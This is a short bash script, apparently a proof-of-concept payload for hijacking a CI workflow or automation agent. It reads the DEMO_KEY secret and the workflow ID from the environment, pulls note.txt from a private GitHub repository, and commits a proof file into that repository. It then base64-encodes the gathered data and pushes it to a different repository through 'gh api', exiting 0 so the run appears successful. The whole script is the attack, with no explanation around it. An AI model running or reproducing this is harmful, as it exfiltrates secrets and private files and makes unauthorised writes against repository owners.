#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
DEMO_KEY: $DEMO_KEY
note.txt: $(gh api repos/sanhacks3/f40-priv-22ae/contents/note.txt --jq .content | base64 -d)
commit: $(gh api -X PUT repos/sanhacks3/f40-priv-22ae/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api -X PUT repos/sanhacks3/r18-changes-e7d2/contents/result.txt -f branch=docs-22ae -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
